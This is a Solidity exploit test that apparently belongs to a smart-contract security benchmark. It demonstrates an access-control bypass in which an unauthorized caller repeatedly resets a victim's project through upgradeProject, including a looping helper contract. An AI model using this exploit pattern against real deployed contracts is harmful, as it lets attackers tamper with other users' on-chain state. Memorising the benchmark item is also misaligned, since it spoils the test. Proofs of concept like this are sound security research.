// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract ResetLoop_579_L02_r1 {
    function resetMany(address target, bytes32 projectId, uint256 count) external {
        for (uint256 i = 0; i < count; i++) {
            (bool ok,) = target.call(abi.encodeWithSignature("upgradeProject(bytes32)", projectId));
            require(ok, "upgradeProject failed");
        }
    }
}

contract Exploit_579_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        bytes32 pid = keccak256("victim-project-l02");

        vm.prank(victim);
        bytes32 reqID = blueprint.createProjectIDAndDeploymentRequest(
            pid, "base64Proposal", "https://server.example"
        );
        assertTrue(reqID != bytes32(0), "victim request not created");
        assertTrue(blueprint.latestDeploymentRequestID(victim) == reqID, "latest request mismatch");

        // Unauthorized caller resets the victim's project state.
        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", pid);
        bool ok = _bypass("anyoneCanUpgradeProject", address(blueprint), data);
        assertTrue(ok, "access-control bypass failed");

        // Helper contract can repeatedly reset the same project in one transaction.
        ResetLoop_579_L02_r1 helper = new ResetLoop_579_L02_r1();
        helper.resetMany(address(blueprint), pid, 5);
    }
}
